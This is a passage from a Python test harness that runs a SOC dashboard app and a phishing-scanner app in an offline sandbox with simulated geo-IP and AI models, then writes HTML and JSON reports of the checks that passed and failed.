  --ok:#3ecf8e;--bad:#ff7a6e;--warn:#e0a43a;--th:#1b2334;--bad-row:rgba(255,122,110,.08);--skip:#4b5568;--target:rgba(230,235,243,.06);color-scheme:dark}}
:root{{padding-top:env(safe-area-inset-top,0px);padding-bottom:env(safe-area-inset-bottom,0px)}}
*{{box-sizing:border-box;margin:0;padding:0}}
html{{scroll-padding-top:env(safe-area-inset-top,0px);background:var(--paper)}}
body{{background:var(--paper);color:var(--ink);font:15px/1.55 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;padding:40px 20px 80px}}
main{{max-width:1080px;margin:0 auto}}
header p{{color:var(--sub);max-width:72ch}}
h1{{font-size:30px;line-height:1.2;font-weight:700;letter-spacing:-.01em;margin-bottom:6px}}
.result{{font-size:20px;font-weight:600;margin:22px 0 4px}}
.result.bad{{color:var(--bad)}} .result.ok{{color:var(--ok)}}
.rack{{background:var(--card);border:1px solid var(--rule);border-radius:6px;padding:16px 18px;margin:18px 0 28px}}
.rack-row{{display:flex;align-items:center;gap:14px;padding:5px 0}}
.rack-l{{width:230px;flex-shrink:0;font-size:13px;color:var(--sub)}}
.rack-c{{display:flex;flex-wrap:wrap;gap:4px}}
.cell{{width:16px;height:16px;border-radius:3px;display:block}}
.cell.ok{{background:var(--ok)}} .cell.skip{{background:var(--skip)}} .cell.bad{{background:var(--bad);outline:2px solid var(--bad-row);outline-offset:1px}}
.cell:focus-visible{{outline:2px solid var(--ink);outline-offset:2px}}
.metrics{{display:grid;grid-template-columns:repeat(auto-fit,minmax(260px,1fr));gap:14px;margin-bottom:34px}}
.metric{{background:var(--card);border:1px solid var(--rule);border-radius:6px;padding:14px 18px}}
.metric h3{{font-size:14px;margin-bottom:8px}}
.metric dl{{display:grid;grid-template-columns:1fr auto;gap:4px 12px;font-size:14px}}
.metric dt{{color:var(--sub)}} .metric dd{{font-weight:600;text-align:right}}
section{{margin-bottom:38px}}
h2{{font-size:20px;margin-bottom:2px;display:flex;align-items:baseline;gap:12px;flex-wrap:wrap}}
h2 .cnt{{font-size:13px;font-weight:500;color:var(--sub)}}
.lede{{color:var(--sub);font-size:14px;margin-bottom:10px;max-width:75ch}}
.tw{{overflow-x:auto;background:var(--card);border:1px solid var(--rule);border-radius:6px}}
table{{width:100%;border-collapse:collapse;font-size:14px}}
th{{text-align:left;font-weight:600;font-size:13px;color:var(--sub);padding:9px 12px;border-bottom:1px solid var(--rule);background:var(--th)}}
td{{padding:9px 12px;border-bottom:1px solid var(--rule);vertical-align:top}}
tr:last-child td{{border-bottom:0}}
tr.bad td{{background:var(--bad-row)}}
tr:target td{{box-shadow:inset 0 0 0 9999px var(--target)}}
.st{{font-weight:700;width:68px}} tr.ok .st{{color:var(--ok)}} tr.bad .st{{color:var(--bad)}} tr.skip .st{{color:var(--sub)}}
.nm{{font-weight:500}}
details{{margin-top:4px}} summary{{cursor:pointer;color:var(--sub);font-size:13px}}
.kv{{display:grid;grid-template-columns:110px 1fr;gap:4px 12px;margin-top:6px;font-size:13px}}
.kv dt{{color:var(--sub)}} .kv dd{{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:12.5px;word-break:break-word}}
footer{{color:var(--sub);font-size:13px;border-top:1px solid var(--rule);padding-top:14px;max-width:75ch}}
@media (max-width:640px){{.rack-row{{flex-direction:column;align-items:flex-start;gap:6px}} .kv{{grid-template-columns:1fr}}}}
@media print{{body{{padding:0}} details{{display:none}}}}
</style></head><body><main>
<header><h1>Sandbox run of {html.escape(bench.target)}</h1>
<p>Run on {html.escape(when)} in {duration:.1f} seconds. The app ran offline with outbound internet blocked, a fake geo-IP service,
{html.escape(ai_mode)}, and a throw-away training store.</p></header>
<p class="result {'ok' if not failures else 'bad'}">{passed} of {len(res) - skipped} checks passed{f" ({skipped} skipped)" if skipped else ""}. {html.escape(headline)}</p>
<div class="rack" aria-label="Every check, grouped by suite">{rack}</div>
<div class="metrics">{''.join(_metric_block(METRIC_TITLES.get(k.rpartition("|")[2], k) + (' + live AI' if bench.live_ai and k.endswith('messages') else ''), v) for k, v in bench.metrics.items() if k.rpartition("|")[2] in METRIC_TITLES)}</div>
{''.join(sections)}
<footer>Blocked outbound attempts during the run: {len(bench.guard.blocked)}. Simulated AI models are deterministic stand-ins that exercise the
app's real request and response handling; they say nothing about how accurate Claude or Gemini are. Run with --live-ai to test the real models.</footer>
</main></body></html>"""
    with open(path_html, "w", encoding="utf-8") as f:
        f.write(page)
    with open(path_json, "w", encoding="utf-8") as f:
        json.dump({"target": bench.target, "passed": passed, "total": len(res), "metrics": bench.metrics,
                   "results": res, "blocked_outbound": bench.guard.blocked}, f, indent=1)


# ══════════════════════════════════════════════════════════════════════════════
# SERVE MODE
# ══════════════════════════════════════════════════════════════════════════════
def serve(bench: Bench, port: int):
    m = bench.mod
    if hasattr(m, "start_demo"):
        m.start_demo()
    if bench.has_pg:
        for e in m.PG_EXAMPLES:
            m.phishguard_scan(e["mode"], e["sender"], e["subject"], e["body"])
    print(f"\nSandbox server: http://127.0.0.1:{port}  (offline · simulated geo + AI · temp training store)")
    print("Demo traffic is streaming in and the built-in examples are pre-scanned. Ctrl+C to stop.\n")
    try:
        m.app.run(host="127.0.0.1", port=port, threaded=True, use_reloader=False)
    finally:
        bench.cleanup()


class Combined:
    """Merges several benches into one report."""
    def __init__(self, benches):
        multi = len(benches) > 1
        self.results = [{**r, "suite": f"{b.target}:{r['suite']}" if multi else r["suite"]} for b in benches for r in b.results]
        self.metrics = {(f"{b.target}|" if multi else "") + k: v for b in benches for k, v in b.metrics.items()}
        self.target = " and ".join(b.target for b in benches)
        self.live_ai = benches[0].live_ai
        self.guard = type("G", (), {"blocked": [x for b in benches for x in b.guard.blocked]})()


def main():
    ap = argparse.ArgumentParser(description="Run the apps in an isolated sandbox and check the results.")
    ap.add_argument("--target", action="append", help="app file to test (repeatable). Default: soc_dashboard.py and phishguard.py")
    ap.add_argument("--suite", action="append", choices=["network", "security", "browser", "messages", "training", "ai", "custom"])
    ap.add_argument("--scenarios", help="JSON file with extra labelled cases")
    ap.add_argument("--live-ai", action="store_true", help="use real ANTHROPIC_API_KEY / GEMINI_API_KEY")
    ap.add_argument("--serve", action="store_true", help="launch the (first) app inside the sandbox for manual testing")
    ap.add_argument("--port", type=int, default=5000)
    ap.add_argument("--out", default=HERE, help="folder for sandbox_report.html and sandbox_results.json")
    args = ap.parse_args()
    targets = args.target or [p for p in (os.path.join(HERE, "soc_dashboard.py"), os.path.join(HERE, "phishguard.py")) if os.path.exists(p)]
    if not targets:
        sys.exit("No app found. Put sandbox.py next to soc_dashboard.py / phishguard.py, or pass --target.")
    for t in targets:
        if not os.path.exists(t):
            sys.exit(f"Target not found: {t}")
    if args.live_ai and not (os.environ.get("ANTHROPIC_API_KEY") or os.environ.get("GEMINI_API_KEY") or os.environ.get("GOOGLE_API_KEY")):
        sys.exit("--live-ai needs ANTHROPIC_API_KEY and/or GEMINI_API_KEY in the environment")
    extra = {}
    if args.scenarios:
        with open(args.scenarios, encoding="utf-8") as f:
            extra = json.load(f)
    if args.serve:
        print(f"Sandbox · serving {os.path.basename(targets[0])} · AI {'live' if args.live_ai else 'simulated'} · outbound internet blocked")
        return serve(Bench(targets[0], args.live_ai), args.port)

    suites = args.suite or ["network", "security", "browser", "messages", "training", "ai"] + (["custom"] if extra else [])
    benches, t0 = [], time.perf_counter()
    for t in targets:
        print(f"Sandbox · {os.path.basename(t)} · AI {'live' if args.live_ai else 'simulated'} · outbound internet blocked")
        bench = Bench(t, args.live_ai)
        try:
            bench.run(suites, extra)
        finally:
            bench.cleanup()
        benches.append(bench)
    dur = time.perf_counter() - t0
    combined = Combined(benches)
    os.makedirs(args.out, exist_ok=True)
    out_html, out_json = os.path.join(args.out, "sandbox_report.html"), os.path.join(args.out, "sandbox_results.json")
    write_report(combined, out_html, out_json, dur)
    fails = [r for r in combined.results if r["passed"] is False]
    ran = [r for r in combined.results if r["passed"] is not None]
    print(f"\n{len(ran) - len(fails)}/{len(ran)} checks passed in {dur:.1f}s"
          + (f" ({len(combined.results) - len(ran)} skipped)" if len(ran) < len(combined.results) else ""))
    for r in fails:
        print(f"  FAIL [{r['suite']}] {r['name']}: expected {r['expected']} — got {r['actual']}")
    print(f"Report: {out_html}\nData:   {out_json}")
    sys.exit(1 if fails else 0)


if __name__ == "__main__":
    main()
